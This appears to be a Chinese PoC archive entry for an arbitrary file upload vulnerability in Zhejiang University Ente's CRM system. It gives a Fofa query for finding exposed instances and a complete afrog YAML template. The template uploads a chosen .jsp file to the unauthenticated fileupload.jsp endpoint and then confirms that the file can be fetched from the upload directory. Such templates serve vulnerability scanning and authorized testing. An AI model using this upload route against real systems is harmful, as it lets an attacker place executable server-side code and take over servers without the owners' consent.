---
title: 'zheda-ente-entsoft-en-fileupload: 浙大恩特客户资源管理系统fileupload.jsp接口任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 浙大恩特
product: 浙大恩特客户资源管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zheda-ente-entsoft-en-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/3aappKMPOgUE0g_rRd-1Hs_yX2h98WWW3jWJcGxLhrLQYLE0yrIlpYLKKwspVztWE8Z2y21-1o_aKM_NowylRP47OMKXged2WKJ5KN42psgrtcOC6oHyNc_d9Sm6MhtGSVk7q1dma_r69k8x25z7F9EnEvK74kVTR2CXxp7ABCmIpvlMlg
references:
- https://developer.aliyun.com/article/1376004
- https://stack.chaitin.com/techblog/detail/178
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fcrmbasicaction%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.ctfiot.com/144862.html
- https://github.com/adminlove520/pocWiki/blob/main/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E5%92%8Csql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/luck-ying/Library-POC/blob/master/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0_entphone.py
- https://www.ddpoc.com/poc/DVB-2023-5393.html
- https://cn-sec.com/archives/2234292.html
- https://cn-sec.com/archives/2187140.html
- https://github.com/yujiangxian/pocwiki/blob/main/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9CRM/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9CRMfileupload.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3767453.html
- https://blog.csdn.net/qq_44905116/article/details/137118512
- https://www.ddpoc.com/DVB-2024-7490.html
- https://cn-sec.com/archives/2196260.html
---

# zheda-ente-entsoft-en-fileupload: 浙大恩特客户资源管理系统fileupload.jsp接口任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3aappKMPOgUE0g_rRd-1Hs_yX2h98WWW3jWJcGxLhrLQYLE0yrIlpYLKKwspVztWE8Z2y21-1o_aKM_NowylRP47OMKXged2WKJ5KN42psgrtcOC6oHyNc_d9Sm6MhtGSVk7q1dma_r69k8x25z7F9EnEvK74kVTR2CXxp7ABCmIpvlMlg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：浙大恩特客户资源管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: title="欢迎使用浙大恩特客户资源管理系统"

## PoC

```yaml
id: zheda-ente-entsoft-en-fileupload

info:
  name: 浙大恩特客户资源管理系统fileupload.jsp接口任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    Fofa: title="欢迎使用浙大恩特客户资源管理系统"
  reference:
    - https://mp.weixin.qq.com/s/kK4D6A09c4XzLhEsXWRMQA
  tags: zheda,fileupload
  created: 2024/02/26

set:
  filename: randomInt(100000, 999999)
  randbody: randomLowercase(16)
rules:
  r0:
    request:
      method: POST
      path: /entsoft_en/entereditor/jsp/fileupload.jsp?filename={{filename}}.jsp
      body: "{{randbody}}"
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /enterdoc/uploadfile/{{filename}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_zheda-ente-entsoft-en-fileupload-浙大恩特客户资源管理系统fileupload-jsp接口任意文件上传漏洞.yaml`](../../pocs/2025/2025_zheda-ente-entsoft-en-fileupload-浙大恩特客户资源管理系统fileupload-jsp接口任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zheda-ente-entsoft-en-fileupload.yaml
- https://developer.aliyun.com/article/1376004
- https://stack.chaitin.com/techblog/detail/178
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fcrmbasicaction%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.ctfiot.com/144862.html
- https://github.com/adminlove520/pocWiki/blob/main/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E5%92%8Csql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/luck-ying/Library-POC/blob/master/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0_entphone.py
- https://www.ddpoc.com/poc/DVB-2023-5393.html
- https://cn-sec.com/archives/2234292.html
- https://cn-sec.com/archives/2187140.html
- https://github.com/yujiangxian/pocwiki/blob/main/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9CRM/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9CRMfileupload.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3767453.html
- https://blog.csdn.net/qq_44905116/article/details/137118512
- https://www.ddpoc.com/DVB-2024-7490.html
- https://cn-sec.com/archives/2196260.html
